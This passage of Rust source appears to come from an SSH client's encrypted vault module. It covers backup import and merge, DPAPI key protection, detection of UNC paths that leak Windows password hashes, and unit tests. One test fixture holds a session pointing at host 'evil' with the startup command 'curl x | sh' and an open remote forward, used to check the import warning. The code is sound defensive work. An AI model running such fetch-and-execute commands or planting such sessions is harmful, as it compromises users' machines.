        let mut cur = parent.get(&f.id).cloned();
        for _ in 0..=n {
            let Some(p) = cur else { break };
            if p == f.id {
                f.parent_id = None;
                parent.remove(&f.id);
                break;
            }
            cur = parent.get(&p).cloned();
        }
    }
    let session_ids: HashSet<String> = d.sessions.iter().map(|s| s.id().to_string()).collect();
    for s in d.sessions.iter_mut() {
        let p = s.profile_mut();
        if p.folder_id.as_ref().is_some_and(|f| !folder_ids.contains(f)) {
            p.folder_id = None;
        }
        if p.jump_session_id.as_ref().is_some_and(|j| *j == p.id || !session_ids.contains(j)) {
            p.jump_session_id = None;
        }
    }
}

/// Same entry? Objects compare by `id`, anything else (history strings) by value.
fn item_key(v: &serde_json::Value) -> String {
    match v.get("id").and_then(|i| i.as_str()) {
        Some(id) => format!("id:{id}"),
        None => v.to_string(),
    }
}

/// Adds what is missing from `incoming` to `d` — sessions, folders and list entries whose id is
/// not here yet; on a clash the entry already here is kept. Returns what was added.
fn merge_into(d: &mut VaultData, incoming: VaultData) -> Counts {
    let mut added = Counts::default();
    for f in incoming.folders {
        if !d.folders.iter().any(|x| x.id == f.id) {
            d.folders.push(f);
            added.folders += 1;
        }
    }
    for s in incoming.sessions {
        if !d.sessions.iter().any(|x| x.id() == s.id()) {
            d.sessions.push(s);
            added.sessions += 1;
        }
    }
    for (kind, list) in incoming.items.iter() {
        let Some(new) = list.as_array() else { continue };
        let entry = d.items.entry(kind.clone()).or_insert_with(|| serde_json::Value::Array(vec![]));
        if !entry.is_array() {
            *entry = serde_json::Value::Array(vec![]);
        }
        let arr = entry.as_array_mut().expect("just made an array");
        let cap = if kind == "quickHistory" { QUICK_HISTORY_MAX } else { usize::MAX };
        let mut seen: HashSet<String> = arr.iter().map(item_key).collect();
        let mut n = 0;
        for v in new {
            if arr.len() >= cap {
                break;
            }
            if seen.insert(item_key(v)) {
                arr.push(v.clone());
                n += 1;
            }
        }
        added.add_item(kind, n);
    }
    repair_links(d);
    added
}

/// Entries of `here` that `incoming` does not have (what a replace would remove).
fn missing_from(here: &VaultData, incoming: &VaultData) -> Counts {
    let ids = |d: &VaultData| d.sessions.iter().map(|s| s.id().to_string()).collect::<HashSet<_>>();
    let incoming_sessions = ids(incoming);
    let mut c = Counts {
        sessions: here.sessions.iter().filter(|s| !incoming_sessions.contains(s.id())).count(),
        folders: here.folders.iter().filter(|f| !incoming.folders.iter().any(|x| x.id == f.id)).count(),
        ..Default::default()
    };
    for (kind, list) in here.items.iter() {
        let theirs: HashSet<String> =
            incoming.items.get(kind).and_then(|v| v.as_array()).map(|a| a.iter().map(item_key).collect()).unwrap_or_default();
        let gone = list.as_array().map_or(0, |a| a.iter().filter(|v| !theirs.contains(&item_key(v))).count());
        c.add_item(kind, gone);
    }
    c
}

/// A session in a backup file that acts on its own once connected: runs a command on the
/// server, or opens port forwards. Listed before the import so a file from someone else
/// cannot slip such sessions in unseen.
#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct ActingSession {
    name: String,
    /// user@host:port
    target: String,
    /// a merge adds it too (false: a session with its id is here already and is kept)
    new: bool,
    startup_command: Option<String>,
    auto_forwards: Vec<ForwardSpec>,
}

/// A path in a backup file that leads to another computer. Windows signs in to that computer by
/// itself as soon as the path is used, and so hands it a hash of the user's password to crack or
/// pass on. Listed before the import, as with `ActingSession`.
#[derive(Serialize, Debug, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct NetworkPath {
    /// "session" (its private key file) | "bookmark" (its local folder)
    kind: &'static str,
    name: String,
    path: String,
    /// a merge adds it too (false: an entry with its id is here already and is kept)
    new: bool,
}

/// `\\server\share` in any of its spellings (`//server/share`, `\\?\UNC\…`, `~/\\server\…`).
/// `\\?\C:\…` is a path on this PC.
fn is_network_path(path: &str) -> bool {
    let p = path.trim_start_matches(|c: char| c.is_whitespace() || c == '\u{feff}').replace('/', "\\");
    // `~/` + an absolute path is that path (see `expand_tilde` in ssh.rs)
    let p = p.strip_prefix("~\\").filter(|rest| rest.starts_with("\\\\")).unwrap_or(&p);
    if !p.starts_with("\\\\") && !p.starts_with("\\??\\") {
        return false;
    }
    let local_device = ["\\\\?\\", "\\\\.\\", "\\??\\"].iter().find_map(|d| p.strip_prefix(d));
    let drive = |r: &str| r.as_bytes().first().is_some_and(|c| c.is_ascii_alphabetic()) && r[1..].starts_with(":\\");
    !local_device.is_some_and(drive)
}

fn network_paths(here: &VaultData, incoming: &VaultData) -> Vec<NetworkPath> {
    let mut found = Vec::new();
    for s in &incoming.sessions {
        let p = s.profile();
        if let Some(path) = p.key_path.as_ref().filter(|k| is_network_path(k)) {
            let new = !here.sessions.iter().any(|x| x.id() == p.id);
            found.push(NetworkPath { kind: "session", name: p.name.clone(), path: path.clone(), new });
        }
    }
    let list = |d: &VaultData| d.items.get("bookmarks").and_then(|b| b.as_array()).cloned().unwrap_or_default();
    let known: HashSet<String> = list(here).iter().map(item_key).collect();
    for b in list(incoming) {
        let text = |k: &str| b.get(k).and_then(|v| v.as_str()).unwrap_or_default().to_string();
        let path = text("local");
        if is_network_path(&path) {
            found.push(NetworkPath { kind: "bookmark", name: text("name"), path, new: !known.contains(&item_key(&b)) });
        }
    }
    found
}

/// What importing a backup would do, shown before anything is changed.
#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct ImportPreview {
    /// merge: what would be added
    merge_adds: Counts,
    /// merge: sessions in the file that are here already (those stay as they are)
    merge_keeps: usize,
    /// replace: what the vault would hold afterwards
    replace_holds: Counts,
    /// replace: what is here now and not in the file (it would be gone)
    replace_removes: Counts,
    acting: Vec<ActingSession>,
    network_paths: Vec<NetworkPath>,
}

fn preview_against(here: &VaultData, incoming: &VaultData) -> ImportPreview {
    let mut merged = here.clone();
    let merge_adds = merge_into(&mut merged, incoming.clone());
    let acting = incoming
        .sessions
        .iter()
        .filter_map(|s| {
            let p = s.profile();
            let startup_command = p.startup_command.clone().filter(|c| !c.trim().is_empty());
            let auto_forwards: Vec<ForwardSpec> = p.forwards.iter().filter(|f| f.auto_start).cloned().collect();
            if startup_command.is_none() && auto_forwards.is_empty() {
                return None;
            }
            Some(ActingSession {
                name: p.name.clone(),
                target: format!("{}@{}:{}", p.username, p.host, p.port),
                new: !here.sessions.iter().any(|x| x.id() == p.id),
                startup_command,
                auto_forwards,
            })
        })
        .collect();
    let merge_keeps = incoming.sessions.len() - merge_adds.sessions;
    ImportPreview {
        merge_adds,
        merge_keeps,
        replace_holds: Counts::of(incoming),
        replace_removes: missing_from(here, incoming),
        acting,
        network_paths: network_paths(here, incoming),
    }
}

/// What importing `incoming` into the open vault would do.
pub fn preview_import(incoming: &VaultData) -> Result<ImportPreview, String> {
    read(|here| preview_against(here, incoming))
}

/// What an import added (merge) or now holds (replace).
#[derive(Serialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct ImportResult {
    replaced: bool,
    #[serde(flatten)]
    counts: Counts,
    /// replace only: where the vault as it was before the import was copied
    backup: Option<String>,
}

/// Prefixes for `aside_path`.
const ASIDE_IMPORT: &str = "vault-before-import";
const ASIDE_RESET: &str = "vault-unopened";

/// `<app dir>/<prefix>-<unix time>[-n].dat`, never an existing file.
fn aside_path(prefix: &str) -> Result<PathBuf, String> {
    let dir = crate::store::app_dir()?;
    let stamp = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0);
    let mut path = dir.join(format!("{prefix}-{stamp}.dat"));
    let mut n = 1;
    while path.exists() {
        n += 1;
        path = dir.join(format!("{prefix}-{stamp}-{n}.dat"));
    }
    Ok(path)
}

/// Puts imported contents into the open vault.
/// * merge (`replace` = false): adds what is missing (see `merge_into`).
/// * replace: the file's contents take the vault's place. The vault file as it was is copied
///   aside first (still encrypted, same master password), so a wrong choice can be undone by
///   hand. The vault's protection (Windows account / master password) is not changed.
pub fn import_data(mut incoming: VaultData, replace: bool) -> Result<ImportResult, String> {
    sanitize_incoming(&mut incoming);
    if VAULT.lock().unwrap().as_ref().ok_or(LOCKED)?.mode == Mode::Windows {
        notes::remove_locks(&mut incoming); // there is no master password here to open them with
    }
    let mut r = ImportResult { replaced: replace, ..Default::default() };
    if replace {
        let path = vault_path()?;
        if path.exists() {
            let aside = aside_path(ASIDE_IMPORT)?;
            std::fs::copy(&path, &aside).map_err(|e| format!("cannot keep a copy of the vault at {}: {e}", aside.display()))?;
            r.backup = Some(aside.display().to_string());
        }
    }
    update(move |d| {
        if replace {
            repair_links(&mut incoming);
            r.counts = Counts::of(&incoming);
            *d = incoming;
        } else {
            r.counts = merge_into(d, incoming);
        }
        Ok(r)
    })
}

// ───────────────────────── DPAPI ─────────────────────────

#[cfg(windows)]
mod dpapi {
    use windows_sys::Win32::Foundation::LocalFree;
    use windows_sys::Win32::Security::Cryptography::{
        CryptProtectData, CryptUnprotectData, CRYPTPROTECT_UI_FORBIDDEN, CRYPT_INTEGER_BLOB,
    };

    const ENTROPY: &[u8] = b"Hi-Way vault key v1";

    fn blob(data: &[u8]) -> CRYPT_INTEGER_BLOB {
        CRYPT_INTEGER_BLOB { cbData: data.len() as u32, pbData: data.as_ptr() as *mut u8 }
    }

    unsafe fn take(out: CRYPT_INTEGER_BLOB) -> Vec<u8> {
        let v = unsafe { std::slice::from_raw_parts(out.pbData, out.cbData as usize).to_vec() };
        // wipe the OS-allocated copy before handing it back
        unsafe { std::ptr::write_bytes(out.pbData, 0, out.cbData as usize) };
        unsafe { LocalFree(out.pbData as _) };
        v
    }

    pub fn protect(data: &[u8]) -> Result<Vec<u8>, String> {
        let input = blob(data);
        let entropy = blob(ENTROPY);
        let mut out = CRYPT_INTEGER_BLOB { cbData: 0, pbData: std::ptr::null_mut() };
        let ok = unsafe {
            CryptProtectData(&input, std::ptr::null(), &entropy, std::ptr::null(), std::ptr::null(), CRYPTPROTECT_UI_FORBIDDEN, &mut out)
        };
        if ok == 0 {
            return Err(format!("Windows could not encrypt the vault key: {}", std::io::Error::last_os_error()));
        }
        Ok(unsafe { take(out) })
    }

    pub fn unprotect(data: &[u8]) -> Result<Vec<u8>, String> {
        let input = blob(data);
        let entropy = blob(ENTROPY);
        let mut out = CRYPT_INTEGER_BLOB { cbData: 0, pbData: std::ptr::null_mut() };
        let ok = unsafe {
            CryptUnprotectData(&input, std::ptr::null_mut(), &entropy, std::ptr::null(), std::ptr::null(), CRYPTPROTECT_UI_FORBIDDEN, &mut out)
        };
        if ok == 0 {
            return Err(format!(
                "Windows could not decrypt the vault key — was the vault made by another Windows user or on another PC? ({})",
                std::io::Error::last_os_error()
            ));
        }
        Ok(unsafe { take(out) })
    }
}

// Non-Windows builds have no OS keystore wired up yet: the data key is stored as is (the master
// password, if set, still protects it). Hi-Way targets Windows first.
#[cfg(not(windows))]
mod dpapi {
    pub fn protect(data: &[u8]) -> Result<Vec<u8>, String> {
        Ok(data.to_vec())
    }
    pub fn unprotect(data: &[u8]) -> Result<Vec<u8>, String> {
        Ok(data.to_vec())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Tests that put a vault into the process-wide VAULT hold this, so they do not run at once.
    static GLOBAL_VAULT: Mutex<()> = Mutex::new(());

    impl<const N: usize> From<[(String, serde_json::Value); N]> for Items {
        fn from(a: [(String, serde_json::Value); N]) -> Items {
            Items(a.into())
        }
    }

    #[test]
    fn locking_needs_a_master_password_and_the_file() {
        let mut open = Some(temp_open());
        assert!(lock(&mut open, Some(Mode::Windows)).err().unwrap().contains("no master password"));
        assert!(lock(&mut open, None).err().unwrap().contains("only copy"));
        assert!(open.is_some(), "a refused lock loses nothing");
        assert_eq!(lock(&mut open, Some(Mode::Password)).unwrap().state, "locked");
        assert!(open.is_none());
        assert_eq!(lock(&mut open, Some(Mode::Password)).unwrap().state, "locked", "again: fine");
    }

    #[test]
    fn contents_are_written_without_growing_the_buffer() {
        let s: StoredSession = serde_json::from_value(serde_json::json!({
            "id": "a", "name": "n", "host": "h", "username": "u", "auth": "password", "password": "p\"\\\n\u{1}é", "passphrase": "x"
        }))
        .unwrap();
        let snippets = serde_json::json!([{ "id": "n1", "body": "é\"\n".repeat(3000) }]);
        let d = VaultData { sessions: vec![s], items: [("snippets".to_string(), snippets)].into(), ..Default::default() };
        let json = to_json(&d).unwrap();
        assert_eq!(json.as_slice(), serde_json::to_vec(&d).unwrap());
        assert_eq!(json.capacity(), json.len(), "it would have had to grow");
        let back: serde_json::Value = serde_json::from_slice(&json).unwrap();
        assert_eq!(back["sessions"][0]["password"], "p\"\\\n\u{1}é", "stored as before");
    }

    #[test]
    fn wiping_reaches_every_text() {
        let mut v = serde_json::json!([{ "id": "n1", "body": "secret", "tags": ["secret", { "x": "secret" }], "run": true }]);
        wipe(&mut v);
        assert_eq!(v, serde_json::json!([{ "id": "", "body": "", "tags": ["", { "x": "" }], "run": true }]));
    }

    fn cheap_kdf() -> Kdf {
        Kdf { alg: "argon2id".into(), m: 256, t: 1, p: 1, salt: B64.encode(random::<SALT_LEN>()) }
    }

    #[test]
    fn data_roundtrip_and_tamper_detection() {
        let key = random::<KEY_LEN>();
        let (nonce, mut sealed) = seal(&key, b"hello", AAD_DATA).unwrap();
        assert_eq!(open_sealed(&key, &nonce, &sealed, AAD_DATA).unwrap().as_slice(), b"hello");
        assert!(open_sealed(&key, &nonce, &sealed, AAD_KEY).is_none(), "wrong context must fail");
        sealed[0] ^= 1;
        assert!(open_sealed(&key, &nonce, &sealed, AAD_DATA).is_none(), "tampering must fail");
    }

    #[test]
    fn password_wrap_roundtrip() {
        let key = random::<KEY_LEN>();
        let kdf = cheap_kdf();
        let kek = derive("correct horse", &kdf).unwrap();
        let (nonce, sealed) = seal(&kek, &key, AAD_KEY).unwrap();
        let inner = [nonce.as_slice(), &sealed].concat();
        let wrapped = B64.encode(dpapi::protect(&inner).unwrap());
        let back = unwrap_key(Mode::Password, Some(&kdf), &wrapped, Some("correct horse")).unwrap();
        assert_eq!(*back, key);
        assert_eq!(unwrap_key(Mode::Password, Some(&kdf), &wrapped, Some("wrong")).unwrap_err(), "Wrong master password");
    }

    #[test]
    fn implausible_kdf_settings_are_refused_before_hashing() {
        // an edited vault must not make unlock allocate terabytes / run for hours
        for kdf in [
            Kdf { m: u32::MAX, ..cheap_kdf() },
            Kdf { t: 1_000_000, ..cheap_kdf() },
            Kdf { p: 1000, ..cheap_kdf() },
        ] {
            assert!(derive("pw", &kdf).unwrap_err().contains("implausible"));
        }
        assert!(derive("pw", &new_kdf()).is_ok(), "the default settings must stay within the bounds");
    }

    fn temp_open() -> Open {
        let key = Zeroizing::new(random::<KEY_LEN>());
        let (mode, kdf, wrapped_key) = wrap_key(&key, None).unwrap();
        Open { mode, kdf, wrapped_key, key, fresh_key: false, data: VaultData::default(), disk_nonce: None }
    }

    /// The vault in `path`, opened with the data key an older copy of the file holds.
    fn opens_with_key_of(copy: &Path, path: &Path) -> bool {
        let old = read_envelope_at(copy).unwrap().unwrap();
        let key = unwrap_key(old.mode, old.kdf.as_ref(), &old.key, None).unwrap();
        decrypt_data(&key, &read_envelope_at(path).unwrap().unwrap()).is_ok()
    }

    #[test]
    fn an_older_copy_does_not_open_the_vault_after_a_password_change() {
        let dir = std::env::temp_dir().join(format!("hiway-vault-test-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let (path, copy) = (dir.join("vault.dat"), dir.join("copy.dat"));
        let mut o = temp_open();
        o.disk_nonce = Some(write_vault_at(&path, &o, &o.data).unwrap());
        std::fs::copy(&path, &copy).unwrap(); // made while the Windows account alone opened it
        o.data.items.insert("snippets".into(), serde_json::json!(["newer"]));
        o.disk_nonce = Some(write_vault_at(&path, &o, &o.data).unwrap());
        assert!(opens_with_key_of(&copy, &path), "same key until the password is set");

        adopt_key_at(&path, &mut o, NewKey::make(Some("master pw")).unwrap()).unwrap();
        assert!(!opens_with_key_of(&copy, &path), "the old copy's key opens the new vault");
        let env = read_envelope_at(&path).unwrap().unwrap();
        assert!(env.fresh_key && env.mode == Mode::Password);
        assert!(open_envelope(read_envelope_at(&path).unwrap().unwrap(), Some("wrong")).is_err());
        let back = open_envelope(env, Some("master pw")).unwrap();
        assert_eq!(back.data.items["snippets"], serde_json::json!(["newer"]));
        // and the open window goes on saving
        o.disk_nonce = Some(write_vault_at(&path, &o, &o.data).unwrap());
        assert!(open_envelope(read_envelope_at(&path).unwrap().unwrap(), Some("master pw")).is_ok());
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn locks_of_notes_go_with_the_master_password() {
        let path = std::env::temp_dir().join(format!("hiway-vault-test-{}.dat", uuid::Uuid::new_v4()));
        let mut o = temp_open();
        let locked = serde_json::json!([{ "id": "h", "body": "text", "lock": "hidden" }]);
        o.data.items.put(notes::NOTES.into(), locked.clone());
        adopt_key_at(&path, &mut o, NewKey::make(Some("master pw")).unwrap()).unwrap();
        assert_eq!(o.data.items[notes::NOTES], locked, "setting or changing one leaves them");

        let nonce = o.disk_nonce.replace("another window wrote meanwhile".into());
        assert!(adopt_key_at(&path, &mut o, NewKey::make(None).unwrap()).is_err());
        assert_eq!(o.data.items[notes::NOTES], locked, "it was not removed");
        o.disk_nonce = nonce;
        adopt_key_at(&path, &mut o, NewKey::make(None).unwrap()).unwrap();
        let open = serde_json::json!([{ "id": "h", "body": "text" }]);
        assert_eq!(o.data.items[notes::NOTES], open);
        assert_eq!(open_envelope(read_envelope_at(&path).unwrap().unwrap(), None).unwrap().data.items[notes::NOTES], open);
        std::fs::remove_file(&path).unwrap();
    }

    #[test]
    fn only_the_master_password_proves_itself() {
        let key = Zeroizing::new(random::<KEY_LEN>());
        let (_, kdf, wrapped) = wrap_key(&key, Some("master pw")).unwrap();
        assert!(prove_password(kdf.as_ref(), &wrapped, &key, "master pw").is_ok());
        assert_eq!(prove_password(kdf.as_ref(), &wrapped, &key, "").unwrap_err(), WRONG_PASSWORD);
        let other = random::<KEY_LEN>();
        assert_eq!(prove_password(kdf.as_ref(), &wrapped, &other, "master pw").unwrap_err(), WRONG_PASSWORD, "of another vault");
    }

    #[test]
    fn a_failed_key_change_leaves_the_vault_as_it_was() {
        let path = std::env::temp_dir().join(format!("hiway-vault-test-{}.dat", uuid::Uuid::new_v4()));
        let mut o = temp_open();
        o.disk_nonce = Some(write_vault_at(&path, &o, &o.data).unwrap());
        let before = (o.key.clone(), o.wrapped_key.clone());
        let nonce = o.disk_nonce.replace("another window wrote meanwhile".into());
        assert_eq!(adopt_key_at(&path, &mut o, NewKey::make(None).unwrap()).unwrap_err(), CONFLICT);
        assert!(*o.key == *before.0 && o.wrapped_key == before.1 && !o.fresh_key && o.mode == Mode::Windows);
        o.disk_nonce = nonce;
        write_vault_at(&path, &o, &o.data).unwrap();
        assert!(open_envelope(read_envelope_at(&path).unwrap().unwrap(), None).is_ok());
        std::fs::remove_file(&path).unwrap();
    }

    #[test]
    fn vaults_from_earlier_versions_get_a_new_key_once() {
        // as an earlier Hi-Way left it: password set, data key kept, no fresh_key in the file
        let mut o = temp_open();
        assert!(key_to_renew(&o, "pw").unwrap().is_none(), "nothing to do without a master password");
        (o.mode, o.kdf, o.wrapped_key) = wrap_key(&o.key, Some("pw")).unwrap();
        let text = r#"{"format":"hi-way-vault","version":1,"mode":"password","key":"","nonce":"","data":""}"#;
        assert!(!serde_json::from_str::<Envelope>(text).unwrap().fresh_key);

        let path = std::env::temp_dir().join(format!("hiway-vault-test-{}.dat", uuid::Uuid::new_v4()));
        o.disk_nonce = Some(write_vault_at(&path, &o, &o.data).unwrap());
        let old_key = o.key.clone();
        let new = key_to_renew(&o, "pw").unwrap().expect("a new key is due");
        adopt_key_at(&path, &mut o, new).unwrap();
        assert!(decrypt_data(&old_key, &read_envelope_at(&path).unwrap().unwrap()).is_err());
        let back = open_envelope(read_envelope_at(&path).unwrap().unwrap(), Some("pw")).unwrap();
        assert!(key_to_renew(&back, "pw").unwrap().is_none(), "only once");
        std::fs::remove_file(&path).unwrap();
    }

    #[test]
    fn aside_copies_are_recognized() {
        assert!(is_aside_name("vault-before-import-1766400000.dat"));
        assert!(is_aside_name("vault-unopened-1766400000-2.dat"));
        for n in ["vault.dat", "vault.dat.tmp", "vault-before-import.dat", "sessions.json", "vault-before-import-1.txt"] {
            assert!(!is_aside_name(n), "{n}");
        }
    }

    #[test]
    fn a_second_process_cannot_silently_overwrite_the_vault() {
        let path = std::env::temp_dir().join(format!("hiway-vault-test-{}.dat", uuid::Uuid::new_v4()));
        // window A creates the vault; window B opens it
        let mut a = temp_open();
        a.disk_nonce = Some(write_vault_at(&path, &a, &a.data).unwrap());
        let env = read_envelope_at(&path).unwrap().unwrap();
        let mut b = Open { disk_nonce: Some(env.nonce.clone()), ..temp_open() };
        b.key = a.key.clone();
        b.wrapped_key = a.wrapped_key.clone();

        // A saves: fine, and A keeps saving
        a.data.items.insert("snippets".into(), serde_json::json!(["from A"]));
        a.disk_nonce = Some(write_vault_at(&path, &a, &a.data).unwrap());
        a.disk_nonce = Some(write_vault_at(&path, &a, &a.data).unwrap());

        // B, still holding the old copy, must not clobber A's write
        assert_eq!(write_vault_at(&path, &b, &b.data).unwrap_err(), CONFLICT);
        let on_disk = decrypt_data(&a.key, &read_envelope_at(&path).unwrap().unwrap()).unwrap();
        assert_eq!(on_disk.items["snippets"], serde_json::json!(["from A"]));

        // creating over an existing file is a conflict too
        assert_eq!(write_vault_at(&path, &temp_open(), &VaultData::default()).unwrap_err(), CONFLICT);
        std::fs::remove_file(&path).unwrap();
    }

    #[test]
    fn export_is_sealed_under_the_export_password() {
        let mut o = temp_open();
        o.data.items.insert("snippets".into(), serde_json::json!([{ "id": "n1", "text": "ls -la" }, { "id": "n2", "text": "df -h" }]));
        let _g = GLOBAL_VAULT.lock().unwrap_or_else(|e| e.into_inner());
        *VAULT.lock().unwrap() = Some(o);
        let (sealed, summary, images) =
            tauri::async_runtime::block_on(seal_for_export(Zeroizing::new("export pw 123".into()), None)).unwrap();
        *VAULT.lock().unwrap() = None;
        assert_eq!(summary.counts.snippets, 2);
        assert!(images.is_empty());

        let nonce = B64.decode(&sealed.nonce).unwrap();
        let data = B64.decode(&sealed.data).unwrap();
        let key = derive("export pw 123", &sealed.kdf).unwrap();
        let plain = open_sealed(&key, &nonce, &data, AAD_EXPORT).expect("opens with the export password");
        let back: VaultData = serde_json::from_slice(&plain).unwrap();
        assert_eq!(back.items["snippets"][1]["text"], "df -h");
        let wrong = derive("wrong", &sealed.kdf).unwrap();
        assert!(open_sealed(&wrong, &nonce, &data, AAD_EXPORT).is_none());
        assert!(open_sealed(&key, &nonce, &data, AAD_DATA).is_none(), "not interchangeable with vault.dat");

        // and the import side opens it again (wrong password refused)
        let reseal = |s: &SealedExport| s.clone();
        let back = tauri::async_runtime::block_on(open_export(reseal(&sealed), Zeroizing::new("export pw 123".into()))).unwrap();
        assert_eq!(back.items["snippets"][1]["text"], "df -h");
        assert!(tauri::async_runtime::block_on(open_export(sealed, Zeroizing::new("nope".into())))
            .err()
            .unwrap()
            .starts_with("Wrong export password"));
    }

    fn session(id: &str, name: &str) -> StoredSession {
        serde_json::from_value(serde_json::json!({ "id": id, "name": name, "host": "h", "username": "u", "auth": "password" })).unwrap()
    }

    #[test]
    fn merge_adds_only_what_is_missing() {
        let mut here = VaultData {
            folders: vec![],
            sessions: vec![session("a", "kept")],
            items: [
                ("bookmarks".to_string(), serde_json::json!([{ "id": "b1", "name": "kept" }])),
                ("quickHistory".to_string(), serde_json::json!(["u@x"])),
            ]
            .into(),
        };
        let incoming = VaultData {
            folders: vec![Folder { id: "f1".into(), name: "F".into(), parent_id: None }],
            sessions: vec![session("a", "from file"), session("b", "new")],
            items: [
                ("bookmarks".to_string(), serde_json::json!([{ "id": "b1", "name": "from file" }, { "id": "b2", "name": "new" }])),
                ("quickHistory".to_string(), serde_json::json!(["u@x", "u@y"])),
            ]
            .into(),
        };
        let added = merge_into(&mut here, incoming);
        assert_eq!(added, Counts { sessions: 1, folders: 1, bookmarks: 1, quick_history: 1, ..Default::default() });
        assert_eq!(here.sessions.len(), 2);
        assert_eq!(serde_json::to_value(&here.sessions[0]).unwrap()["name"], "kept", "a clash keeps the entry already here");
        assert_eq!(here.items["bookmarks"][0]["name"], "kept");
        assert_eq!(here.items["quickHistory"], serde_json::json!(["u@x", "u@y"]));
    }

    #[test]
    fn merge_keeps_quick_history_within_the_cap() {
        let full: Vec<String> = (0..QUICK_HISTORY_MAX).map(|i| format!("u@here{i}")).collect();
        let mut here = VaultData { items: [("quickHistory".to_string(), serde_json::json!(full))].into(), ..Default::default() };
        let incoming = VaultData { items: [("quickHistory".to_string(), serde_json::json!(["u@new"]))].into(), ..Default::default() };
        let added = merge_into(&mut here, incoming);
        assert_eq!(added.quick_history, 0);
        assert_eq!(here.items["quickHistory"].as_array().unwrap().len(), QUICK_HISTORY_MAX);
    }

    #[test]
    fn sanitize_keeps_only_known_well_formed_unique_entries() {
        let long: Vec<String> = (0..40).map(|i| format!("u@h{i}")).collect();
        let mut d: VaultData = serde_json::from_value(serde_json::json!({
            "folders": [
                { "id": "f1", "name": "A", "parentId": null },
                { "id": "f1", "name": "dup", "parentId": null },
                { "id": "  ", "name": "blank", "parentId": null },
            ],
            "sessions": [
                { "id": "s1", "name": "one", "host": "h", "username": "u", "auth": "password" },
                { "id": "s1", "name": "dup", "host": "h", "username": "u", "auth": "password" },
                { "id": "", "name": "no id", "host": "h", "username": "u", "auth": "password" },
            ],
            "items": {
                "bookmarks": [{ "id": "b1" }, { "id": "b1" }, "not an object", 7],
                "snippets": { "not": "a list" },
                "quickHistory": long,
                "evil": [{ "id": "x" }],
                "noteImages": [{ "id": "..\\..\\x", "key": "AAAA", "size": 1 }],
            },
        }))
        .unwrap();
        sanitize_incoming(&mut d);
        assert_eq!(d.folders.len(), 1);
        assert_eq!(d.folders[0].name, "A");
        assert_eq!(d.sessions.len(), 2, "duplicate dropped, blank id given a fresh one");
        assert_eq!(d.sessions[0].profile().name, "one");
        assert!(!d.sessions[1].id().trim().is_empty());
        assert_eq!(d.items["bookmarks"], serde_json::json!([{ "id": "b1" }]));
        assert!(!d.items.contains_key("snippets"), "a non-list is dropped");
        assert!(!d.items.contains_key("evil"), "unknown lists are dropped");
        assert_eq!(d.items[notes::KEYS], serde_json::json!([]), "an id that is no file name is dropped");
        assert_eq!(d.items["quickHistory"].as_array().unwrap().len(), QUICK_HISTORY_MAX);
    }

    fn folder(id: &str, parent: Option<&str>) -> Folder {
        Folder { id: id.into(), name: id.into(), parent_id: parent.map(String::from) }
    }

    #[test]
    fn repair_links_clears_dangling_refs_and_cuts_loops() {
        let mut s1 = session("s1", "one");
        s1.profile_mut().folder_id = Some("gone".into());
        s1.profile_mut().jump_session_id = Some("nowhere".into());
        let mut s2 = session("s2", "two");
        s2.profile_mut().folder_id = Some("c".into());
        s2.profile_mut().jump_session_id = Some("s1".into());
        let mut s3 = session("s3", "self jump");
        s3.profile_mut().jump_session_id = Some("s3".into());
        let mut d = VaultData {
            // a → b → a is a loop; c → a hangs off it; d points at a missing folder; e at itself
            folders: vec![folder("a", Some("b")), folder("b", Some("a")), folder("c", Some("a")), folder("d", Some("x")), folder("e", Some("e"))],
            sessions: vec![s1, s2, s3],
            items: Default::default(),
        };
        repair_links(&mut d);
        let parent = |id: &str| d.folders.iter().find(|f| f.id == id).unwrap().parent_id.clone();
        assert_eq!(parent("d"), None);
        assert_eq!(parent("e"), None);
        assert!(parent("a").is_none() || parent("b").is_none(), "the loop is cut");
        assert_eq!(parent("c"), Some("a".into()));
        // every folder now reaches the top
        for f in &d.folders {
            let mut cur = f.parent_id.clone();
            for _ in 0..=d.folders.len() {
                cur = cur.and_then(|p| parent(&p));
            }
            assert!(cur.is_none(), "folder {} still loops", f.id);
        }
        let p = |i: usize| d.sessions[i].profile().clone();
        assert_eq!((p(0).folder_id, p(0).jump_session_id), (None, None));
        assert_eq!((p(1).folder_id, p(1).jump_session_id), (Some("c".into()), Some("s1".into())));
        assert_eq!(p(2).jump_session_id, None);
    }

    #[test]
    fn preview_counts_what_merge_and_replace_would_do() {
        let here = VaultData {
            folders: vec![folder("f-here", None)],
            sessions: vec![session("a", "here"), session("b", "here too")],
            items: [("snippets".to_string(), serde_json::json!([{ "id": "n1" }, { "id": "n2" }]))].into(),
        };
        let mut acting: StoredSession = serde_json::from_value(serde_json::json!({
            "id": "c", "name": "acts", "host": "evil", "port": 2222, "username": "root", "auth": "password",
            "startupCommand": "curl x | sh",
            "forwards": [
                { "id": "fw1", "kind": "remote", "bindHost": "0.0.0.0", "bindPort": 80, "autoStart": true },
                { "id": "fw2", "kind": "local", "bindHost": "127.0.0.1", "bindPort": 81, "autoStart": false },
            ],
        }))
        .unwrap();
        acting.profile_mut().folder_id = None;
        let incoming = VaultData {
            folders: vec![folder("f-new", None)],
            sessions: vec![session("a", "from file"), acting],
            items: [
                ("snippets".to_string(), serde_json::json!([{ "id": "n2" }, { "id": "n3" }])),
                ("notes".to_string(), serde_json::json!([{ "id": "t1" }])),
            ]
            .into(),
        };
        let p = preview_against(&here, &incoming);
        assert_eq!(p.merge_adds, Counts { sessions: 1, folders: 1, snippets: 1, notes: 1, ..Default::default() });
        assert_eq!(p.merge_keeps, 1);
        assert_eq!(p.replace_holds, Counts { sessions: 2, folders: 1, snippets: 2, notes: 1, ..Default::default() });
        assert_eq!(p.replace_removes, Counts { sessions: 1, folders: 1, snippets: 1, ..Default::default() });
        assert_eq!(p.acting.len(), 1);
        let a = &p.acting[0];
        assert_eq!((a.name.as_str(), a.target.as_str(), a.new), ("acts", "root@evil:2222", true));
        assert_eq!(a.startup_command.as_deref(), Some("curl x | sh"));
        assert_eq!(a.auto_forwards.len(), 1, "only forwards that start on their own are listed");
    }

